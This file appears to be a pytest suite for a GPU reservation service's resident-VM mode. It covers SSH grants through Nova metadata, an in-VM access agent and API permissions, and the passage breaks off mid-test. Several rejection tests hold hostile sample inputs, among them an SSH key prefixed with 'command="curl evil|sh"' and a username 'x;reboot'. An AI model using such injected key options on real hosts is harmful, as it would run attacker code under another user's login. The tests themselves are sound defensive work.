"""Resident GPU reservation mode: lanes, SSH grants through Nova metadata, and the in-VM agent."""

import base64
import json
import re
from contextlib import asynccontextmanager
from datetime import UTC, datetime, timedelta
from types import SimpleNamespace
from unittest.mock import AsyncMock
from uuid import uuid4

import pytest
import pytest_asyncio
import yaml
from fastapi import HTTPException
from pydantic import ValidationError
from sqlalchemy.ext.asyncio import async_sessionmaker, create_async_engine

from app.models.db import GpuReservation, GpuReservationDomainSettings, GpuResidentInstance, GpuUserSshKey
from app.models.gpu_reservations import (
    AddGpuSshKeyRequest,
    CreateResidentReservationRequest,
    GpuReservationMode,
    ResidentAccessKey,
    UpdateResidentReservationRequest,
    normalize_ssh_public_key,
)
from app.services import gpu_access, gpu_keys, gpu_resident
from app.services import gpu_reservations as base
from app.services.cloudinit import compose_userdata

DOMAIN = "domain-1"
PROJECT = "project-1"
USER = "user-1"
NOW = datetime.now(UTC)
ED25519 = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPublicKeyMaterialForTestsOnly000000000000"
RSA = "ssh-rsa " + "A" * 740
TOKEN = {
    "project_id": PROJECT,
    "domain_id": DOMAIN,
    "user_id": USER,
    "username": "alice.kim",
    "is_domain_manager": True,
}


def _naive(value: datetime) -> datetime:
    return value.astimezone(UTC).replace(tzinfo=None)


@pytest_asyncio.fixture
async def store(tmp_path, monkeypatch):
    engine = create_async_engine(f"sqlite+aiosqlite:///{tmp_path / 'gpu.sqlite'}")
    async with engine.begin() as conn:
        for model in (GpuReservation, GpuResidentInstance, GpuReservationDomainSettings, GpuUserSshKey):
            await conn.run_sync(model.__table__.create)
    factory = async_sessionmaker(engine, expire_on_commit=False)
    monkeypatch.setattr(base, "get_session_factory", lambda: factory)
    monkeypatch.setattr(base, "is_db_available", lambda: True)
    monkeypatch.setattr(base, "_lock_profiles", AsyncMock())
    monkeypatch.setattr(base, "_verify_project_writer", AsyncMock(return_value={"roles": ["member"]}))
    monkeypatch.setattr(base, "_verify_project_domain", AsyncMock())

    async def passthrough(fn, *args, **kwargs):
        return fn(*args, **kwargs)

    monkeypatch.setattr(gpu_resident, "run_native", passthrough)
    yield factory
    await engine.dispose()


async def _seed_mode(factory, mode="resident"):
    async with factory() as session:
        session.add(GpuReservationDomainSettings(domain_id=DOMAIN, mode=mode))
        await session.commit()


async def _seed_resident(
    factory, *, name="lane-a", status="ready", instance_id="srv-a", floating_ip="203.0.113.7", trust_id="trust-a"
):
    resident = GpuResidentInstance(
        resident_id=str(uuid4()),
        domain_id=DOMAIN,
        project_id=PROJECT,
        created_by=USER,
        name=name,
        gpu_profile="h100",
        resource_class="CUSTOM_PCI_10DE_2330",
        gpu_count=1,
        profile_fingerprint="a" * 64,
        instance_request={"flavor_id": "flavor-1", "name": name},
        status=status,
        instance_id=instance_id,
        floating_ip=floating_ip,
        trust_id=trust_id,
    )
    async with factory() as session:
        session.add(resident)
        await session.commit()
    return resident


async def test_resident_settings_only_expose_instance_specs_to_managers(store):
    old = await _seed_resident(store, name="previous")
    current = await _seed_resident(store, name="current")
    spec = {"image_id": "image-1", "network_id": "network-1", "boot_volume_size_gb": 256}
    async with store() as session:
        row = await session.get(GpuResidentInstance, current.resident_id)
        row.instance_request = {**row.instance_request, **spec}
        await session.commit()

    settings = await gpu_resident.get_settings({**TOKEN, "is_domain_manager": True})
    managed = {row["resident_id"]: row for row in settings["resident_instances"]}
    assert {key: managed[current.resident_id][key] for key in spec} == spec
    assert {key: managed[old.resident_id][key] for key in spec} == dict.fromkeys(spec)

    settings = await gpu_resident.get_settings({**TOKEN, "is_domain_manager": False})
    assert {row["resident_id"] for row in settings["resident_instances"]} == {old.resident_id, current.resident_id}
    assert all(spec.keys().isdisjoint(row) for row in settings["resident_instances"])


def _request(resident_id, *, start, hours=2, key=ED25519):
    return CreateResidentReservationRequest.model_validate(
        {
            "resident_id": resident_id,
            "starts_at": start.isoformat(),
            "ends_at": (start + timedelta(hours=hours)).isoformat(),
            "ssh_public_key": key,
        }
    )


async def _reservation_row(factory, resident, *, status, start, end, **extra):
    row = GpuReservation(
        reservation_id=str(uuid4()),
        domain_id=DOMAIN,
        project_id=PROJECT,
        user_id=USER,
        gpu_profile="h100",
        resource_class="CUSTOM_PCI_10DE_2330",
        profile_fingerprint="a" * 64,
        gpu_count=1,
        starts_at=_naive(start),
        ends_at=_naive(end),
        status=status,
        instance_request={"resident_id": resident.resident_id},
        revision="b" * 32,
        mode="resident",
        resident_id=resident.resident_id,
        access_user="alice_kim_1a2b3c4d",
        ssh_public_key=ED25519,
        floating_ip=resident.floating_ip,
        **extra,
    )
    async with factory() as session:
        session.add(row)
        await session.commit()
    return row


class FakeCompute:
    def __init__(self):
        self.calls = []

    def set_server_metadata(self, server_id, **metadata):
        self.calls.append(("set", server_id, metadata))

    def delete_server_metadata(self, server_id, keys):
        self.calls.append(("delete", server_id, list(keys)))


@pytest.fixture
def vm(monkeypatch):
    """One reachable VM; tests describe its server record through ``vm.server``."""
    compute = FakeCompute()
    state = SimpleNamespace(compute=compute, server=None, started=[], opened=0)

    @asynccontextmanager
    async def connection(row):
        if not row.trust_id:
            raise gpu_resident.ResidentDelegationMissing
        state.opened += 1
        yield SimpleNamespace(compute=compute, _afterglow_project_id=row.project_id)

    monkeypatch.setattr(gpu_resident, "_resident_connection", connection)
    monkeypatch.setattr(gpu_resident.nova, "get_server", lambda conn, server_id: state.server)
    monkeypatch.setattr(gpu_resident.nova, "start_server", lambda conn, server_id: state.started.append(server_id))
    return state


def _server(resident, *, status="ACTIVE", metadata=None):
    return SimpleNamespace(
        project_id=PROJECT,
        status=status,
        metadata={"afterglow_gpu_resident_id": resident.resident_id, **(metadata or {})},
    )


# --- identity and key handling ------------------------------------------------


def test_linux_username_keeps_valid_names_and_never_collides_after_rewrites():
    assert gpu_access.linux_username("jung-geun", "u-1") == "jung-geun"
    rewritten = gpu_access.linux_username("Jung.Geun@lab.example", "u-1")
    other = gpu_access.linux_username("jung_geun_lab_example", "u-2")
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", rewritten)
    assert rewritten != gpu_access.linux_username("Jung.Geun@lab.example", "u-2")
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", other)
    for reserved in ("root", "ubuntu", "systemd-network", "afterglow"):
        assert gpu_access.linux_username(reserved, "u-1") != reserved
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", gpu_access.linux_username("1234", "u-1"))
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", gpu_access.linux_username(None, "u-1"))


def test_public_key_normalization_drops_options_and_comments_and_rejects_injection():
    assert normalize_ssh_public_key(ED25519 + " laptop comment") == ED25519
    for hostile in (
        'command="curl evil|sh" ' + ED25519,
        ED25519 + "\nssh-rsa " + "A" * 40,
        "ssh-dss AAAA" + "A" * 40,
        "not a key",
        "",
    ):
        with pytest.raises(ValueError):
            normalize_ssh_public_key(hostile)


def test_resident_request_needs_exactly_one_key_source_and_bounded_window():
    start = datetime(2030, 1, 1, tzinfo=UTC)
    base_body = {
        "resident_id": str(uuid4()),
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
    }
    with pytest.raises(ValidationError):
        CreateResidentReservationRequest.model_validate(base_body)
    with pytest.raises(ValidationError):
        CreateResidentReservationRequest.model_validate({**base_body, "key_name": "k", "ssh_public_key": ED25519})
    with pytest.raises(ValidationError):
        CreateResidentReservationRequest.model_validate(
            {**base_body, "key_name": "k", "ends_at": (start + timedelta(hours=49)).isoformat()}
        )


def test_access_metadata_fits_nova_limits_and_reassembles_the_key():
    metadata = gpu_access.access_metadata("res-1", "alice", datetime(2030, 1, 1, tzinfo=UTC), RSA)
    assert all(len(value) <= 255 for value in metadata.values())
    chunks = [metadata[f"{gpu_access.KEY_PREFIX}{index}"] for index in range(len(metadata) - 3)]
    assert "".join(chunks) == RSA
    assert metadata[gpu_access.EXPIRES_KEY] == str(int(datetime(2030, 1, 1, tzinfo=UTC).timestamp()))
    with pytest.raises(HTTPException):
        gpu_access.access_metadata("res-1", "alice", datetime(2030, 1, 1, tzinfo=UTC), "x" * 1300)


def test_on_demand_userdata_quotes_values_and_matches_requested_account():
    document = yaml.safe_load(gpu_access.on_demand_userdata("alice", public_key=ED25519, github_username=None))
    entry = document["users"][1]
    assert document["users"][0] == "default"
    assert entry["name"] == "alice" and entry["ssh_authorized_keys"] == [ED25519]
    github = yaml.safe_load(gpu_access.on_demand_userdata("alice", public_key=None, github_username="octocat"))
    assert github["users"][1]["ssh_import_id"] == ["gh:octocat"]
    with pytest.raises(HTTPException):
        gpu_access.on_demand_userdata("alice", public_key=None, github_username=None)


def test_resident_agent_is_a_script_part_that_survives_managed_cloud_config():
    import base64
    import email

    script = gpu_access.resident_agent_userdata()
    assert script.startswith("#!/bin/bash")
    managed = base64.b64encode(b"#cloud-config\nwrite_files: []\nruncmd: []\n").decode()
    merged = email.message_from_bytes(base64.b64decode(compose_userdata(managed, script)))
    assert [part.get_content_type() for part in merged.get_payload()] == ["text/cloud-config", "text/x-shellscript"]


# --- the agent that runs inside the resident VM --------------------------------


@pytest.fixture
def agent(tmp_path, monkeypatch):
    namespace = {"__name__": "agent_under_test"}
    exec(compile(gpu_access.AGENT_SOURCE, "afterglow-access-agent", "exec"), namespace)
    namespace["STATE_PATH"] = str(tmp_path / "state.json")
    actions = []
    namespace["grant"] = lambda entry, managed: actions.append(("grant", entry["user"], entry["key"]))
    namespace["revoke"] = lambda user: actions.append(("revoke", user))
    return SimpleNamespace(ns=namespace, actions=actions)


def _grant_meta(user="alice", expires=4_000_000_000, key=ED25519, reservation="res-1"):
    meta = gpu_access.access_metadata(reservation, user, datetime.fromtimestamp(expires, UTC), key)
    return dict(meta)


def test_agent_accepts_only_wellformed_unexpired_grants(agent):
    parse = agent.ns["parse_grant"]
    assert parse(_grant_meta(), 1_000)["user"] == "alice"
    assert parse(_grant_meta(), 5_000_000_000) is None
    for hostile_user in ("root", "Alice", "al ice", "ubuntu", "x;reboot", ""):
        assert parse(_grant_meta(user=hostile_user), 1_000) is None
    tampered = _grant_meta()
    tampered[f"{gpu_access.KEY_PREFIX}0"] = 'command="id" ' + ED25519
    assert parse(tampered, 1_000) is None
    assert parse(_grant_meta(key=RSA), 1_000)["key"] == RSA
    assert parse({}, 1_000) is None


def test_agent_grants_then_revokes_when_metadata_disappears(agent, monkeypatch):
    ns = agent.ns
    meta = {"value": _grant_meta()}
    ns["fetch_meta"] = lambda: meta["value"]
    ns["main"]()
    assert agent.actions == [("grant", "alice", ED25519)]
    ns["main"]()
    assert agent.actions == [("grant", "alice", ED25519)]  # unchanged grant is not rewritten
    meta["value"] = {}
    ns["main"]()
    assert agent.actions[-1] == ("revoke", "alice")
    ns["main"]()
    assert agent.actions.count(("revoke", "alice")) == 1


def test_agent_hands_the_vm_to_the_next_user_and_enforces_expiry_offline(agent, monkeypatch):
    ns = agent.ns
    meta = {"value": _grant_meta(user="alice")}
    ns["fetch_meta"] = lambda: meta["value"]
    ns["main"]()
    meta["value"] = _grant_meta(user="bob", reservation="res-2")
    ns["main"]()
    assert agent.actions == [("grant", "alice", ED25519), ("revoke", "alice"), ("grant", "bob", ED25519)]
    # Metadata service unreachable: keep the grant until its own expiry, then withdraw it.
    ns["fetch_meta"] = lambda: None
    ns["main"]()
    assert ("revoke", "bob") not in agent.actions
    ns["time"] = SimpleNamespace(time=lambda: 5_000_000_000)
    ns["main"]()
    assert agent.actions[-1] == ("revoke", "bob")


# --- service behaviour --------------------------------------------------------


async def test_mode_switch_is_blocked_while_the_other_mode_has_open_work(store):
    assert (await gpu_resident.get_settings(TOKEN))["mode"] == "on_demand"
    await gpu_resident.set_mode(TOKEN, GpuReservationMode.RESIDENT)
    resident = await _seed_resident(store)
    start = datetime.now(UTC) + timedelta(hours=1)
    held = await _reservation_row(store, resident, status="scheduled", start=start, end=start + timedelta(hours=1))
    with pytest.raises(HTTPException) as open_work:
        await gpu_resident.set_mode(TOKEN, GpuReservationMode.ON_DEMAND)
    assert open_work.value.detail == "gpu_reservation_mode_has_open_reservations"
    async with store() as session:
        stored = await session.get(GpuReservation, held.reservation_id)
        stored.status = "cancelled"
        await session.commit()
    with pytest.raises(HTTPException) as keeps_vm:
        await gpu_resident.set_mode(TOKEN, GpuReservationMode.ON_DEMAND)
    assert keeps_vm.value.detail == "gpu_reservation_mode_has_resident_instances"
    async with store() as session:
        await session.delete(await session.get(GpuResidentInstance, resident.resident_id))
        await session.commit()
    assert (await gpu_resident.set_mode(TOKEN, GpuReservationMode.ON_DEMAND))["mode"] == "on_demand"


async def test_each_resident_vm_is_an_exclusive_lane_and_users_get_distinct_accounts(store):
    await _seed_mode(store)
    lane_a, lane_b = await _seed_resident(store, name="lane-a"), await _seed_resident(store, name="lane-b")
    start = datetime.now(UTC).replace(microsecond=0) + timedelta(hours=1)
    first = await gpu_resident.create_resident_reservation(object(), TOKEN, _request(lane_a.resident_id, start=start))
    assert first["mode"] == "resident" and first["status"] == "scheduled"
    assert first["access"]["command"] == f"ssh {first['access']['user']}@203.0.113.7"
    assert re.fullmatch(r"[a-z_][a-z0-9_-]{0,31}", first["access"]["user"]) and first["access"]["user"] != "alice.kim"

    with pytest.raises(HTTPException) as taken:
        await gpu_resident.create_resident_reservation(
            object(), {**TOKEN, "user_id": "user-2"}, _request(lane_a.resident_id, start=start + timedelta(hours=1))
        )
    assert taken.value.detail == "gpu_resident_window_taken"
    await gpu_resident.create_resident_reservation(
        object(), TOKEN, _request(lane_a.resident_id, start=start + timedelta(hours=2))
    )  # adjacent windows share a boundary, not a minute
    other_lane = await gpu_resident.create_resident_reservation(
        object(), {**TOKEN, "user_id": "user-2"}, _request(lane_b.resident_id, start=start)
    )
    assert other_lane["resident_id"] == lane_b.resident_id


async def test_resident_reservations_require_resident_mode_and_existing_lane(store):
    start = datetime.now(UTC) + timedelta(hours=1)
    lane = await _seed_resident(store)
    with pytest.raises(HTTPException) as wrong_mode:
        await gpu_resident.create_resident_reservation(object(), TOKEN, _request(lane.resident_id, start=start))
    assert wrong_mode.value.detail == "gpu_reservation_mode_on_demand"
    await _seed_mode(store)
    with pytest.raises(HTTPException) as unknown:
        await gpu_resident.create_resident_reservation(object(), TOKEN, _request(str(uuid4()), start=start))
    assert unknown.value.status_code == 404


async def test_grant_publishes_only_the_requesters_account_and_clears_stale_keys(store, vm):
    lane = await _seed_resident(store)
    vm.server = _server(lane, metadata={f"{gpu_access.KEY_PREFIX}3": "stale", "unrelated": "kept"})
    now = datetime.now(UTC)
    row = await _reservation_row(
        store, lane, status="scheduled", start=now - timedelta(minutes=1), end=now + timedelta(hours=2)
    )
    await gpu_resident._grant(row, now)
    assert [call[0] for call in vm.compute.calls] == ["delete", "set"]
    assert vm.compute.calls[0][2] == [f"{gpu_access.KEY_PREFIX}3"]
    published = vm.compute.calls[1][2]
    assert published[gpu_access.USER_KEY] == "alice_kim_1a2b3c4d"
    assert published[gpu_access.RESERVATION_KEY] == row.reservation_id
    assert published[f"{gpu_access.KEY_PREFIX}0"] == ED25519
    stored = await base._read_reservation(row.reservation_id)
    assert (stored.status, stored.instance_id, stored.floating_ip) == ("active", "srv-a", "203.0.113.7")


async def test_grant_waits_for_a_ready_vm_without_touching_it(store, vm):
    lane = await _seed_resident(store, status="starting")
    now = datetime.now(UTC)
    row = await _reservation_row(
        store, lane, status="scheduled", start=now - timedelta(minutes=1), end=now + timedelta(hours=1)
    )
    await gpu_resident._grant(row, now)
    stored = await base._read_reservation(row.reservation_id)
    assert (stored.status, stored.last_error_code) == ("waiting_capacity", "gpu_resident_not_ready")
    assert vm.opened == 0 and vm.compute.calls == []
    vm.server = _server(lane, status="BUILD")
    async with store() as session:
        (await session.get(GpuResidentInstance, lane.resident_id)).status = "ready"
        await session.commit()
    await gpu_resident._grant(stored, now)
    assert vm.compute.calls == []
    assert (await base._read_reservation(row.reservation_id)).status == "waiting_capacity"


async def test_grant_refuses_a_server_that_is_not_the_registered_resident(store, vm):
    lane = await _seed_resident(store)
    vm.server = SimpleNamespace(project_id=PROJECT, status="ACTIVE", metadata={"afterglow_gpu_resident_id": "other"})
    now = datetime.now(UTC)
    row = await _reservation_row(
        store, lane, status="scheduled", start=now - timedelta(minutes=1), end=now + timedelta(hours=1)
    )
    await gpu_resident._grant(row, now)
    assert vm.compute.calls == []
    async with store() as session:
        assert (await session.get(GpuResidentInstance, lane.resident_id)).last_error_code == (
            "gpu_resident_instance_identity_unverified"
        )


async def test_revoke_never_removes_a_successors_grant(store, vm):
    lane = await _seed_resident(store)
    now = datetime.now(UTC)
    ended = await _reservation_row(
        store,
        lane,
        status="active",
        start=now - timedelta(hours=2),
        end=now - timedelta(minutes=1),
        instance_id="srv-a",
    )
    vm.server = _server(lane, metadata={gpu_access.RESERVATION_KEY: "someone-else", gpu_access.USER_KEY: "bob"})
    await gpu_resident._revoke(ended, now)
    assert vm.compute.calls == []
    stored = await base._read_reservation(ended.reservation_id)
    assert stored.status == "completed" and stored.resource_released_at is not None

    mine = await _reservation_row(
        store,
        lane,
        status="active",
        start=now - timedelta(hours=2),
        end=now - timedelta(minutes=1),
        instance_id="srv-a",
    )
    vm.server = _server(
        lane,
        metadata={
            gpu_access.RESERVATION_KEY: mine.reservation_id,
            gpu_access.USER_KEY: "alice",
            gpu_access.EXPIRES_KEY: "1",
            f"{gpu_access.KEY_PREFIX}0": ED25519,
        },
    )
    await gpu_resident._revoke(mine, now)
    assert vm.compute.calls[0][2] == [
        gpu_access.RESERVATION_KEY,
        gpu_access.USER_KEY,
        gpu_access.EXPIRES_KEY,
        f"{gpu_access.KEY_PREFIX}0",
    ]


async def test_tick_withdraws_finished_access_before_issuing_the_next_on_one_vm(store, monkeypatch):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    now = datetime.now(UTC).replace(microsecond=0)
    ended = await _reservation_row(
        store, lane, status="active", start=now - timedelta(hours=2), end=now, instance_id="srv-a"
    )
    waiting = await _reservation_row(store, lane, status="scheduled", start=now, end=now + timedelta(hours=1))
    order = []
    monkeypatch.setattr(gpu_resident, "_advance_resident", AsyncMock())
    monkeypatch.setattr(gpu_resident, "_revoke", AsyncMock(side_effect=lambda row, _: order.append(("revoke", row))))
    monkeypatch.setattr(gpu_resident, "_grant", AsyncMock(side_effect=lambda row, _: order.append(("grant", row))))
    await gpu_resident.resident_tick(now=now)
    assert [(kind, row.reservation_id) for kind, row in order] == [
        ("revoke", ended.reservation_id),
        ("grant", waiting.reservation_id),
    ]


@pytest.mark.parametrize(
    ("native", "expected_status", "starts"),
    [("ACTIVE", "ready", []), ("SHUTOFF", "starting", ["srv-a"]), ("ERROR", "error", [])],
)
async def test_resident_vm_is_kept_running_but_never_replaced(store, vm, native, expected_status, starts):
    await _seed_mode(store)
    lane = await _seed_resident(store, status="starting")
    vm.server = _server(lane, status=native)
    await gpu_resident._maintain_resident(lane, datetime.now(UTC))
    stored = await gpu_resident._read_resident(lane.resident_id)
    assert stored.status == expected_status
    assert vm.started == starts


async def test_missing_resident_vm_is_reported_not_recreated(store, vm, monkeypatch):
    lane = await _seed_resident(store, status="ready")

    def gone(conn, server_id):
        raise RuntimeError("404")

    monkeypatch.setattr(gpu_resident.nova, "get_server", gone)
    await gpu_resident._maintain_resident(lane, datetime.now(UTC))
    stored = await gpu_resident._read_resident(lane.resident_id)
    assert (stored.status, stored.last_error_code) == ("error", "gpu_resident_instance_missing")


def test_ssh_command_is_visible_only_to_the_reservation_owner():
    now = datetime.now(UTC)
    row = SimpleNamespace(
        reservation_id=str(uuid4()),
        mode="resident",
        resident_id=str(uuid4()),
        domain_id=DOMAIN,
        project_id=PROJECT,
        user_id=USER,
        gpu_profile="h100",
        gpu_count=1,
        starts_at=_naive(now),
        ends_at=_naive(now + timedelta(hours=1)),
        status="active",
        instance_id="srv-a",
        instance_request={},
        last_error_code=None,
        resource_released_at=None,
        revision="b" * 32,
        access_user="alice",
        floating_ip="203.0.113.7",
        note=None,
    )
    owner = base._dto(row, project_id=PROJECT, user_id=USER, now=now)
    assert owner["access"] == {"user": "alice", "host": "203.0.113.7", "command": "ssh alice@203.0.113.7"}
    colleague = base._dto(row, project_id=PROJECT, user_id="user-2", now=now)
    stranger = base._dto(row, project_id="project-2", user_id="user-3", now=now)
    assert colleague["access"] is None and stranger["access"] is None
    assert json.dumps(stranger).count("203.0.113.7") == 0


# --- HTTP wiring --------------------------------------------------------------


def _api(monkeypatch, *, manager: bool):
    from fastapi import FastAPI
    from fastapi.exceptions import RequestValidationError

    from app.api.compute.gpu_reservations import router
    from app.api.deps import get_os_conn_write, get_token_info, require_project_write
    from app.main import creation_validation_exception_handler
    from app.services import domain_scope

    monkeypatch.setattr(domain_scope, "domain_context", lambda user_id, domain_id: {"is_domain_manager": manager})
    app = FastAPI()
    app.include_router(router, prefix="/api/v1")
    app.dependency_overrides[get_token_info] = lambda: dict(TOKEN)
    app.dependency_overrides[require_project_write] = lambda: dict(TOKEN)
    app.dependency_overrides[get_os_conn_write] = lambda: object()
    app.add_exception_handler(RequestValidationError, creation_validation_exception_handler)
    return app


async def _call(app, method, path, **kwargs):
    from httpx import ASGITransport, AsyncClient

    async with AsyncClient(transport=ASGITransport(app=app), base_url="http://test") as client:
        return await client.request(method, path, **kwargs)


async def test_only_domain_managers_can_change_mode_or_manage_resident_vms(monkeypatch):
    set_mode = AsyncMock(return_value={"domain_id": DOMAIN, "mode": "resident"})
    add = AsyncMock()
    remove = AsyncMock()
    monkeypatch.setattr(gpu_resident, "set_mode", set_mode)
    monkeypatch.setattr(gpu_resident, "add_resident", add)
    monkeypatch.setattr(gpu_resident, "remove_resident", remove)
    vm_body = {"name": "lane-a", "image_id": "image-1", "flavor_id": "flavor-1"}

    member = _api(monkeypatch, manager=False)
    for method, path, body in (
        ("PUT", "/api/v1/gpu-reservations/settings", {"mode": "resident"}),
        ("POST", "/api/v1/gpu-reservations/resident-instances", vm_body),
        ("DELETE", f"/api/v1/gpu-reservations/resident-instances/{uuid4()}", None),
    ):
        response = await _call(member, method, path, json=body)
        assert response.status_code == 403, path
    set_mode.assert_not_awaited()
    add.assert_not_awaited()
    remove.assert_not_awaited()

    manager = _api(monkeypatch, manager=True)
    response = await _call(manager, "PUT", "/api/v1/gpu-reservations/settings", json={"mode": "resident"})
    assert response.status_code == 200 and response.json()["mode"] == "resident"
    assert set_mode.await_args.args[1] is GpuReservationMode.RESIDENT
    assert (
        await _call(manager, "PUT", "/api/v1/gpu-reservations/settings", json={"mode": "sometimes"})
    ).status_code == 422
    assert response.headers["cache-control"] == "no-store"


async def test_resident_reservation_endpoint_rejects_ambiguous_keys_without_echoing_them(monkeypatch):
    create = AsyncMock()
    monkeypatch.setattr(gpu_resident, "create_resident_reservation", create)
    start = datetime(2030, 1, 1, tzinfo=UTC)
    response = await _call(
        _api(monkeypatch, manager=False),
        "POST",
        "/api/v1/gpu-reservations/resident",
        json={
            "resident_id": str(uuid4()),
            "starts_at": start.isoformat(),
            "ends_at": (start + timedelta(hours=1)).isoformat(),
            "key_name": "laptop",
            "ssh_public_key": ED25519,
        },
    )
    assert response.status_code == 422
    assert ED25519 not in response.text
    assert response.headers["cache-control"] == "no-store"
    create.assert_not_awaited()


def _distinct_key(index: int) -> str:
    return "ssh-ed25519 " + base64.b64encode(bytes([index + 1]) * 40).decode()


async def test_registered_keys_are_deduplicated_limited_and_private_to_their_owner(store):
    first = await gpu_keys.add_key(
        TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(0) + " laptop"})
    )
    assert first["comment"] == "laptop" and first["fingerprint"].startswith("SHA256:")
    again = await gpu_keys.add_key(TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(0)}))
    assert again["key_id"] == first["key_id"]
    assert [key["key_id"] for key in (await gpu_keys.list_keys(TOKEN))["keys"]] == [first["key_id"]]
    assert "public_key" not in first  # the listing never needs to echo the key itself

    stranger = {**TOKEN, "user_id": "user-2"}
    assert (await gpu_keys.list_keys(stranger))["keys"] == []
    with pytest.raises(HTTPException) as foreign_delete:
        await gpu_keys.delete_key(stranger, first["key_id"])
    assert foreign_delete.value.status_code == 404

    for index in range(1, 20):
        await gpu_keys.add_key(TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(index)}))
    with pytest.raises(HTTPException) as full:
        await gpu_keys.add_key(TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(30)}))
    assert full.value.detail == "gpu_ssh_key_limit_reached"
    await gpu_keys.delete_key(TOKEN, first["key_id"])
    assert len((await gpu_keys.list_keys(TOKEN))["keys"]) == 19


async def test_a_reservation_copies_the_registered_key_and_never_uses_another_users(store):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    mine = await gpu_keys.add_key(TOKEN, AddGpuSshKeyRequest.model_validate({"public_key": RSA}))
    start = datetime.now(UTC).replace(microsecond=0) + timedelta(hours=1)
    body = {
        "resident_id": lane.resident_id,
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
    }
    created = await gpu_resident.create_resident_reservation(
        object(), TOKEN, CreateResidentReservationRequest.model_validate({**body, "key_id": mine["key_id"]})
    )
    async with store() as session:
        assert (await session.get(GpuReservation, created["reservation_id"])).ssh_public_key == RSA

    await gpu_keys.delete_key(TOKEN, mine["key_id"])
    async with store() as session:  # the copy outlives the registry entry
        assert (await session.get(GpuReservation, created["reservation_id"])).ssh_public_key == RSA

    with pytest.raises(HTTPException) as gone:
        await gpu_resident.create_resident_reservation(
            object(),
            TOKEN,
            CreateResidentReservationRequest.model_validate(
                {
                    **body,
                    "starts_at": (start + timedelta(hours=5)).isoformat(),
                    "ends_at": (start + timedelta(hours=6)).isoformat(),
                    "key_id": mine["key_id"],
                }
            ),
        )
    assert gone.value.detail == "gpu_reservation_key_unavailable"
    theirs = await gpu_keys.add_key(
        {**TOKEN, "user_id": "user-2"}, AddGpuSshKeyRequest.model_validate({"public_key": _distinct_key(0)})
    )
    with pytest.raises(HTTPException) as foreign:
        await gpu_resident.create_resident_reservation(
            object(),
            TOKEN,
            CreateResidentReservationRequest.model_validate(
                {
                    **body,
                    "starts_at": (start + timedelta(hours=8)).isoformat(),
                    "ends_at": (start + timedelta(hours=9)).isoformat(),
                    "key_id": theirs["key_id"],
                }
            ),
        )
    assert foreign.value.detail == "gpu_reservation_key_unavailable"


def test_registered_key_ids_must_be_the_only_key_source_and_well_formed():
    start = datetime(2030, 1, 1, tzinfo=UTC)
    body = {
        "resident_id": str(uuid4()),
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
    }
    CreateResidentReservationRequest.model_validate({**body, "key_id": "a" * 64})
    for extra in ({"key_id": "a" * 64, "key_name": "k"}, {"key_id": "not-a-hash"}, {"key_id": "A" * 64}):
        with pytest.raises(ValidationError):
            CreateResidentReservationRequest.model_validate({**body, **extra})


async def test_key_endpoints_are_private_to_the_caller_and_never_echo_a_rejected_key(monkeypatch):
    add = AsyncMock(return_value={"key_id": "a" * 64})
    delete = AsyncMock(return_value={"key_id": "a" * 64})
    monkeypatch.setattr(gpu_keys, "add_key", add)
    monkeypatch.setattr(gpu_keys, "delete_key", delete)
    app = _api(monkeypatch, manager=False)  # keys are personal: no manager authority is involved

    created = await _call(
        app, "POST", "/api/v1/gpu-reservations/keys", json={"public_key": _distinct_key(0) + " me@host"}
    )
    assert created.status_code == 201 and created.headers["cache-control"] == "no-store"
    assert add.await_args.args[1].comment == "me@host"

    hostile = 'command="curl evil|sh" ' + ED25519
    rejected = await _call(app, "POST", "/api/v1/gpu-reservations/keys", json={"public_key": hostile})
    assert rejected.status_code == 422 and "curl evil" not in rejected.text
    assert (await _call(app, "DELETE", "/api/v1/gpu-reservations/keys/not-a-hash")).status_code == 422
    assert (await _call(app, "DELETE", f"/api/v1/gpu-reservations/keys/{'a' * 64}")).status_code == 200
    delete.assert_awaited_once()


async def test_a_reservation_note_is_trimmed_shown_to_everyone_and_replaced_on_edit(store):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    start = datetime.now(UTC).replace(microsecond=0) + timedelta(hours=1)
    body = {
        "resident_id": lane.resident_id,
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
        "ssh_public_key": RSA,
    }
    created = await gpu_resident.create_resident_reservation(
        object(), TOKEN, CreateResidentReservationRequest.model_validate({**body, "note": "  LLM 파인튜닝  "})
    )
    assert created["note"] == "LLM 파인튜닝"
    other_project = {**TOKEN, "project_id": "project-2", "user_id": "user-2"}
    rows = (
        await base.list_reservations(
            object(), other_project, starts_at=start - timedelta(hours=1), ends_at=start + timedelta(hours=3)
        )
    )["items"]
    assert [row["note"] for row in rows] == ["LLM 파인튜닝"]
    assert created["booked_by"].startswith("alice") and rows[0]["booked_by"] == created["booked_by"]
    assert (
        rows[0]["access"] is None and rows[0]["revision"] is None
    )  # identity label only; key, IP and command stay private

    edited = await gpu_resident.update_resident_reservation(
        object(),
        TOKEN,
        created["reservation_id"],
        UpdateResidentReservationRequest.model_validate(
            {
                "revision": created["revision"],
                "starts_at": body["starts_at"],
                "ends_at": body["ends_at"],
                "ssh_public_key": RSA,
                "note": "   ",
            }
        ),
    )
    assert edited["note"] is None


def test_a_reservation_note_is_bounded_and_single_line():
    start = datetime(2030, 1, 1, tzinfo=UTC)
    body = {
        "resident_id": str(uuid4()),
        "starts_at": start.isoformat(),
        "ends_at": (start + timedelta(hours=1)).isoformat(),
        "ssh_public_key": RSA,
    }
    assert CreateResidentReservationRequest.model_validate({**body, "note": "x" * 120}).note == "x" * 120
    for note in ("x" * 121, "line\nbreak"):
        with pytest.raises(ValidationError):
